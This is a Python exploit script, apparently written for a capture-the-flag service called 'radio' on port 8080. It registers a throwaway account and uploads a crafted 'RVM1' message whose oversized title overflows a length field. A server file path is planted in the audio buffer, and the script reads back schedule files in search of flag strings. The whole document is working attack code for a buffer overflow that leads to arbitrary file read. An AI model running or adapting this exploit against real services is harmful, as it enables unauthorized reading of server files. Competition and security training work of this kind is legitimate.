#!/usr/bin/env python3
import base64, json, random, re, sys, time, urllib.request, urllib.error

def http(url, data=None, auth=None):
    req = urllib.request.Request(url, method="POST" if data else "GET")
    if auth:
        req.add_header("Authorization", "Basic " + base64.b64encode(auth.encode()).decode())
    if data:
        req.data = json.dumps(data).encode()
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def wait_for_service(base, attempts=10):
    for _ in range(attempts):
        st, body = http(base + "/api/stats")
        if st == 200 and b'"state":2' in body:
            return True
        time.sleep(0.5)
    return False

def build_rvm(title, audio):
    buf = bytearray(41 + len(title) + 2 + len(audio))
    buf[:4] = b"RVM1"
    import struct
    struct.pack_into("<I", buf, 4, 1)
    struct.pack_into("<I", buf, 8, 12)
    struct.pack_into("<I", buf, 12, 41)
    buf[16] = len(title)
    struct.pack_into("<I", buf, 37, len(title) + 2 + len(audio))
    buf[41:41+len(title)] = title
    struct.pack_into("<H", buf, 41+len(title), len(audio))
    buf[41+len(title)+2:] = audio
    return bytes(buf)

def main():
    if len(sys.argv) < 2:
        print("usage: python3 v3_overflow.py <ip>")
        return 1
    base = f"http://{sys.argv[1]}:8080"
    login = f"a{random.randrange(10**8)}"
    pin = f"p{random.randrange(10**8)}"
    auth = f"{login}:{pin}"
    http(base + "/api/register", {"login": login, "pin": pin, "phone": "1234567890"})

    st, body = http(base + "/api/schedule", auth=auth)
    if st != 200:
        print(f"[-] schedule list: {st}")
        return 1
    items = json.loads(body).get("items", [])
    for item in items:
        file_id = item.get("id", "")
        target = f"/var/lib/radio/sched/{file_id}.plst"

        title = bytearray(b"P" * 57)
        title[56] = 0xd0

        audio = bytearray(1024)
        audio[:len(target)+1] = target.encode() + b"\x00"

        st, body = http(base + "/api/messages", {
            "rvm_b64": base64.b64encode(build_rvm(bytes(title), bytes(audio))).decode()
        }, auth)
        if st != 201:
            continue
        ids = json.loads(body).get("ids", [])
        if not ids:
            continue

        st, body = http(base + f"/api/messages/{ids[0]}", auth=auth)
        if st >= 500 and wait_for_service(base):
            st, body = http(base + f"/api/messages/{ids[0]}", auth=auth)
        if st != 200:
            continue
        audio_b64 = json.loads(body).get("audio_b64", "")
        if not audio_b64:
            continue
        contents = base64.b64decode(audio_b64).decode(errors="replace").rstrip("\x00")
        m = re.search(r"flag\{[^}]+\}", contents)
        if m:
            print(m.group(0))
            return 0
    print("[-] no flag in schedule")
    return 1

if __name__ == "__main__":
    sys.exit(main())
